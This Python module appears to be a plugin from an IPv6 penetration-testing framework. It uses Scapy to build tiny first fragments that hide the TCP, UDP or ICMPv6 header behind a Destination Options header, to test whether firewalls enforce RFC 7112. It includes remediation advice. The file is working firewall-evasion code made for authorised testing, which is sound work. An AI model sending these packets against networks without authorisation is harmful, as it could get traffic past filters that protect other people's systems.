"""Tiny first fragment that hides the upper-layer header (survey 2.7).

Root cause: a stateless ACL/firewall classifies a flow by reading the transport header
(ports, ICMPv6 type) at the front of the first fragment. If the attacker pushes a
Destination Options header in front and fragments so small that the first fragment
carries only that header, the upper-layer header is not present in the first fragment at
all - the filter cannot classify it and may fail open. RFC 7112 forbids this: the first
fragment MUST contain the entire IPv6 header chain up to and including the upper-layer
header. This module builds the violating packet to test whether a device enforces 7112.
"""
from __future__ import annotations

from scapy.layers.inet import TCP, UDP
from scapy.layers.inet6 import ICMPv6EchoRequest, IPv6, PadN
from scapy.packet import Raw

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


class TinyFragment(AttackPlugin):
    id = "frag-tiny"
    name = "Tiny first fragment (incomplete header chain)"
    category = "frag"
    aliases = ("tiny-frag",)
    description = (
        "Fragment so small the first fragment holds only a Destination Options header and "
        "not the upper-layer header (RFC 7112 violation) - to probe filter fail-open."
    )
    survey_ref = "2.7"
    rfc_refs = ("RFC 7112", "RFC 8200 Sec 4.5")
    efficacy = (
        "Only against a filter that fails open when the L4 header is not in the first fragment "
        "(RFC 7112 requires drop); an RFC 7112-compliant drop neutralises it."
    )
    severity = "high"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("fragsize", "bytes per fragment; keep it just above the 48-byte "
                         "unfragmentable header so the L4 header spills to later fragments",
                         default=56, type=int),
            PluginOption("proto", "upper-layer protocol pushed into later fragments",
                         default="icmp6", choices=["icmp6", "tcp", "udp"]),
            PluginOption("dport", "destination port when proto is tcp or udp",
                         default=80, type=int),
            PluginOption("dst-mac", "explicit dst MAC (skips ND resolution)", default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        src_ip = ctx.src_ip
        dst = ctx.target_host("2001:db8::1")
        # 56 => 8 fragmentable bytes per fragment; the Destination Options header alone
        # fills the first fragment, leaving no room for the upper-layer header.
        fragsize = max(56, int(ctx.opt("fragsize", 56)))
        proto = ctx.opt("proto", "icmp6")
        dport = int(ctx.opt("dport", 80))

        if proto == "tcp":
            l4 = TCP(sport=40000, dport=dport, flags="S") / Raw(b"Z" * 16)
        elif proto == "udp":
            l4 = UDP(sport=40000, dport=dport) / Raw(b"Z" * 24)
        else:
            l4 = ICMPv6EchoRequest(data=b"Z" * 32)

        inner = (IPv6(src=src_ip, dst=dst)
                 / wire.dest_opts([PadN(optdata=b"\x00" * 6)])
                 / l4)
        frags = wire.fragment_chain(inner, fragsize=fragsize)

        dst_mac = wire.peer_mac(dst, ctx.interface,
                                sending=ctx.mode.sends_packets, explicit=ctx.opt("dst-mac"))
        return [wire.ether_for(dst, src_mac, dst_mac) / f for f in frags]

    def remediation(self) -> str:
        return (
            "Drop first fragments that do not contain the complete IPv6 header chain and "
            "upper-layer header (RFC 7112); do not fail open on unclassifiable fragments."
        )
